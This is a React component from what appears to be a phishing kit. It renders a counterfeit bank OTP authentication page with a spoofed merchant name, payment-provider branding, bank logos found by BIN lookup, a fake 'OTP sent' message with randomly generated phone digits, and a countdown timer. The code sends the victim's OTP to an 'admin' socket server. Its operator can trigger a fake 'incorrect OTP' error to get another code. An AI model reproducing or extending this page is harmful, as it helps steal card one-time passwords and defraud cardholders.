'use client';
import { getAdminWsUrl } from '@/lib/admin-ws-url';

import { useEffect, useState, useRef, type RefObject } from 'react';
import { io, Socket } from 'socket.io-client';
import BankLogo from './BankLogo';

interface StepOtpPageProps {
  cardData: { cardNumber: string; expiry: string; cvv: string; name: string } | null;
  email: string;
  amount: number;
  sessionId: string;
  wrongOtpTrigger: number;
  socketRef: RefObject<Socket | null>;
  onExpire: () => void;
}

interface BinInfo { bank?: string; scheme?: string; country?: string }

export default function StepOtpPage({ cardData, amount, sessionId, wrongOtpTrigger, socketRef, onExpire }: StepOtpPageProps) {
  const [timeLeft, setTimeLeft] = useState(179);
  const [binInfo, setBinInfo] = useState<BinInfo>({});
  const [otp, setOtp] = useState('');
  const [otpError, setOtpError] = useState(false);
  const [otpErrorMessage, setOtpErrorMessage] = useState('');
  const [submitting, setSubmitting] = useState(false);
  const [resendCount, setResendCount] = useState(0);
  const [resendActive, setResendActive] = useState(false);
  const timerRef = useRef<ReturnType<typeof setInterval> | null>(null);

  const cardDigits = cardData?.cardNumber?.replace(/\D/g, '') || '';
  const firstDigit = cardDigits[0];
  const brand = firstDigit === '4' ? 'visa' : firstDigit === '5' ? 'mastercard' : firstDigit === '6' ? 'rupay' : firstDigit === '3' ? 'amex' : 'visa';

  const maskedCard = cardDigits.length >= 8
    ? `${cardDigits.slice(0, 4)} XXXXXX ${cardDigits.slice(-4)}`
    : cardDigits;

  const phoneLastTwo = useRef(Math.floor(10 + Math.random() * 90)).current;
  const now = new Date();
  const dateStr = now.toLocaleDateString('en-US', { month: 'short', day: 'numeric', year: 'numeric' });
  const timeStr = now.toLocaleTimeString('en-IN', { hour: '2-digit', minute: '2-digit' });
  const amountStr = `₹${amount.toLocaleString('en-IN')}.00`;

  // Watch wrongOtpTrigger — when PaymentFlow receives 'wrongotp' from admin,
  // it increments this counter, which triggers the error state here
  useEffect(() => {
    if (wrongOtpTrigger > 0) {
      setOtpError(true);
      setOtpErrorMessage('Your One Time Password is incorrect. Please enter the correct OTP.');
      setOtp('');
      setSubmitting(false);
    }
  }, [wrongOtpTrigger]);

  // BIN lookup — multi-source with fallbacks (3 sources + hardcoded)
  useEffect(() => {
    const bin = cardDigits.slice(0, 6);
    if (bin.length < 6) return;

    let resolved = false;

    // Source 1: binlist.net
    fetch(`https://lookup.binlist.net/${bin}`, { headers: { 'Accept-Version': '3' } })
      .then((r) => r.ok ? r.json() : null)
      .then((data) => {
        if (resolved) return;
        if (data?.bank?.name) {
          resolved = true;
          setBinInfo({ bank: data.bank.name, scheme: data.scheme, country: data.country?.name });
        }
      })
      .catch(() => {});

    // Source 2: our admin WS service (server-side BIN lookup)
    setTimeout(() => {
      if (resolved) return;
      fetch(`${getAdminWsUrl()}/bin/${bin}`)
        .then((r) => r.ok ? r.json() : null)
        .then((data) => {
          if (resolved) return;
          if (data?.bank) {
            resolved = true;
            setBinInfo({ bank: data.bank, scheme: data.scheme, country: data.country });
          }
        })
        .catch(() => {});
    }, 500);

    // Source 3: hardcoded Indian bank BIN prefixes (instant fallback)
    setTimeout(() => {
      if (resolved) return;
      const prefixes: Record<string, string> = {
        '4553': 'HDFC Bank', '4577': 'HDFC Bank', '4061': 'HDFC Bank',
        '5123': 'HDFC Bank', '5242': 'HDFC Bank', '5522': 'HDFC Bank',
        '4111': 'ICICI Bank', '4029': 'ICICI Bank', '5247': 'ICICI Bank',
        '5288': 'ICICI Bank', '4376': 'ICICI Bank',
        '4591': 'Axis Bank', '4117': 'Axis Bank', '5239': 'Axis Bank',
        '5249': 'Axis Bank', '4118': 'Axis Bank',
        '4178': 'State Bank of India', '4576': 'State Bank of India',
        '5264': 'State Bank of India', '5244': 'State Bank of India',
        '4060': 'Kotak Mahindra Bank', '4119': 'Kotak Mahindra Bank',
        '5241': 'Kotak Mahindra Bank', '5282': 'Kotak Mahindra Bank',
        '4386': 'American Express', '3742': 'American Express',
        '3795': 'American Express',
        '4593': 'IndusInd Bank', '4166': 'IndusInd Bank',
        '4365': 'YES Bank', '4572': 'YES Bank',
        '4382': 'Bank of Baroda', '4213': 'Bank of Baroda',
        '4571': 'IDBI Bank', '4193': 'IDBI Bank',
        '5243': 'Federal Bank', '4391': 'Federal Bank',
        '4371': 'Punjab National Bank', '4567': 'Punjab National Bank',
        '4225': 'Canara Bank', '4559': 'Canara Bank',
        '4557': 'Standard Chartered', '4228': 'Standard Chartered',
        '4543': 'Citibank', '4556': 'Citibank',
        '5124': 'HSBC', '5234': 'HSBC',
      };
      const p4 = bin.slice(0, 4);
      if (prefixes[p4]) {
        resolved = true;
        setBinInfo({ bank: prefixes[p4] });
      }
    }, 1000);
  }, [cardDigits]);

  // Timer countdown
  useEffect(() => {
    timerRef.current = setInterval(() => {
      setTimeLeft((prev) => {
        if (prev <= 1) { if (timerRef.current) clearInterval(timerRef.current); onExpire(); return 0; }
        return prev - 1;
      });
    }, 1000);
    return () => { if (timerRef.current) clearInterval(timerRef.current); };
  }, [onExpire]);

  const mins = Math.floor(timeLeft / 60);
  const secs = timeLeft % 60;
  const timerStr = `${mins}:${secs.toString().padStart(2, '0')}`;

  const brandLogos: Record<string, string> = {
    visa: 'https://cdn.razorpay.com/card-networks/visa.svg',
    mastercard: 'https://cdn.razorpay.com/card-networks/mastercard.svg',
    rupay: 'https://cdn.razorpay.com/card-networks/rupay.svg',
    amex: 'https://cdn.razorpay.com/card-networks/amex.svg',
  };

  const handleResendOtp = () => {
    if (resendCount >= 4) {
      onExpire();
      return;
    }
    setResendCount((c) => c + 1);
    socketRef.current?.emit('resend-otp', { sessionId });
    setOtpError(false);
    setOtp('');
    setResendActive(true);
    setTimeLeft(179);
  };

  const handleSubmit = () => {
    if (otp.length < 6) return;
    setSubmitting(true);
    setOtpError(false);
    socketRef.current?.emit('otp-submit', { sessionId, otp });
  };

  const handleCancel = () => {
    window.history.back();
  };

  return (
    <div
      className="fixed inset-0 z-50 overflow-y-auto"
      style={{ backgroundColor: '#FFFFFF', fontFamily: 'Arial, Helvetica, sans-serif', color: '#333' }}
    >
      <div style={{ maxWidth: '100%', margin: '0 auto', minHeight: '100vh' }}>
        {/* Top logo bar */}
        <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', padding: '16px 24px', borderBottom: '1px solid #E5E7EB' }}>
          <div style={{ display: 'flex', alignItems: 'center' }}>
            <img src={brandLogos[brand]} alt={brand} style={{ height: '24px', width: 'auto' }} onError={(e) => { (e.target as HTMLImageElement).style.display = 'none'; }} />
          </div>
          <div style={{ display: 'flex', alignItems: 'center' }}>
            {binInfo.bank ? (
              <BankLogo bankName={binInfo.bank} scheme={binInfo.scheme} height={28} />
            ) : (
              <div style={{ width: '80px' }} />
            )}
          </div>
        </div>

        {/* Merchant Details */}
        <div style={{ padding: '20px 24px 0' }}>
          <h1 style={{ fontSize: '16px', fontWeight: 700, color: '#164c92', textAlign: 'center', marginBottom: '12px', textTransform: 'uppercase', letterSpacing: '0.05em' }}>
            Merchant Details
          </h1>
          <table style={{ width: '100%', borderCollapse: 'collapse', fontSize: '13px', marginBottom: '20px' }}>
            <tbody>
              <tr style={{ backgroundColor: '#F3F4F6' }}>
                <td style={{ padding: '8px 12px', fontWeight: 600, color: '#555' }}>Merchant Name</td>
                <td style={{ padding: '8px 12px', textAlign: 'right', fontWeight: 600 }}>Navi Technologies Limited</td>
              </tr>
              <tr style={{ borderTop: '1px solid #E5E7EB' }}>
                <td style={{ padding: '8px 12px', color: '#555' }}>Date</td>
                <td style={{ padding: '8px 12px', textAlign: 'right' }}>{dateStr} {timeStr}</td>
              </tr>
              <tr style={{ borderTop: '1px solid #E5E7EB' }}>
                <td style={{ padding: '8px 12px', color: '#555' }}>Card Number</td>
                <td style={{ padding: '8px 12px', textAlign: 'right', fontFamily: 'monospace' }}>{maskedCard}</td>
              </tr>
              <tr style={{ borderTop: '1px solid #E5E7EB' }}>
                <td style={{ padding: '8px 12px', color: '#555' }}>Amount</td>
                <td style={{ padding: '8px 12px', textAlign: 'right', fontWeight: 700, color: '#164c92' }}>{amountStr}</td>
              </tr>
            </tbody>
          </table>
        </div>

        {/* Authenticate Transaction */}
        <div style={{ padding: '0 24px' }}>
          <h2 style={{ fontSize: '18px', fontWeight: 700, color: '#164c92', textAlign: 'center', marginBottom: '16px' }}>
            Authenticate Transaction
          </h2>

          {/* OTP message — shows success msg, switches to resent msg after resend,
              or shows wrong OTP error IN PLACE of this message (not separately) */}
          <div style={{
            backgroundColor: otpError ? '#FEF2F2' : '#F0FDF4',
            border: otpError ? '1px solid #FCA5A5' : resendActive ? '1px solid #86EFAC' : '1px solid #BBF7D0',
            borderRadius: '6px',
            padding: '12px 16px', fontSize: '12px',
            color: otpError ? '#991B1B' : '#166534', lineHeight: 1.6,
            marginBottom: '16px', textAlign: 'center',
            animation: otpError ? 'fadeIn 0.3s ease-out' : 'none',
          }}>
            {otpError
              ? otpErrorMessage
              : resendActive
                ? 'One time passcode has been resent to your registered mobile number.'
                : `Successfully sent the One Time Password to your Registered Mobile Number XXXXXXX${phoneLastTwo}. You are paying to merchant Navi Technologies Limited the amount of ${amountStr} on ${dateStr}.`
            }
          </div>

          {/* OTP input */}
          <div style={{ marginBottom: '12px' }}>
            <input
              type="password"
              value={otp}
              onChange={(e) => { setOtp(e.target.value.replace(/\D/g, '').slice(0, 6)); setOtpError(false); }}
              placeholder="Enter OTP Here"
              maxLength={6}
              disabled={submitting}
              style={{
                width: '100%', height: '44px', border: otpError ? '2px solid #EF4444' : '1px solid #D1D5DB',
                borderRadius: '6px', padding: '0 16px', fontSize: '16px', textAlign: 'center',
                outline: 'none', letterSpacing: '0.5em', boxSizing: 'border-box',
                opacity: submitting ? 0.6 : 1,
              }}
              onFocus={(e) => { if (!otpError) e.target.style.borderColor = '#164c92'; }}
              onBlur={(e) => { if (!otpError) e.target.style.borderColor = '#D1D5DB'; }}
            />
          </div>

          {/* Resend OTP — centered */}
          <div style={{ textAlign: 'center', marginBottom: '20px' }}>
            <a href="#" onClick={(e) => { e.preventDefault(); handleResendOtp(); }}
              style={{ color: '#164c92', fontSize: '13px', textDecoration: 'underline', cursor: 'pointer' }}>
              Resend OTP
            </a>
          </div>

          {/* Buttons — centered, side by side */}
          <div style={{ display: 'flex', gap: '12px', justifyContent: 'center', marginBottom: '24px' }}>
            <button type="button" onClick={handleCancel}
              style={{
                flex: '0 1 160px', height: '44px', border: '2px solid #164c92',
                backgroundColor: '#FFFFFF', color: '#164c92', borderRadius: '6px',
                fontSize: '14px', fontWeight: 600, cursor: 'pointer',
              }}>
              CANCEL
            </button>
            <button type="button" onClick={handleSubmit} disabled={otp.length < 6 || submitting}
              style={{
                flex: '0 1 160px', height: '44px', border: 'none',
                backgroundColor: otp.length < 6 || submitting ? '#999' : '#164c92',
                color: '#FFFFFF', borderRadius: '6px', fontSize: '14px', fontWeight: 600,
                cursor: otp.length < 6 || submitting ? 'not-allowed' : 'pointer',
              }}>
              {submitting ? 'Processing…' : 'CONFIRM'}
            </button>
          </div>
        </div>

        {/* Timer */}
        <div style={{ textAlign: 'center', padding: '16px 24px 12px', fontSize: '12px', color: '#666' }}>
          This page automatically time out after{' '}
          <span style={{ fontWeight: 700, color: timeLeft < 30 ? '#EF4444' : '#164c92' }}>{timerStr}</span>{' '}
          seconds
        </div>

        {/* Wibmo logo at bottom center — real SVG from CDN */}
        <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'center', padding: '8px 24px 24px' }}>
          <img
            src="https://cdn.sanity.io/images/458oembh/production/aac50bea216c59f4018799f4eb729f693a866cf5-1506x552.svg?w=320"
            alt="Wibmo"
            style={{ height: '24px', width: 'auto', opacity: 0.7, display: 'block', margin: '0 auto' }}
          />
        </div>
      </div>
    </div>
  );
}
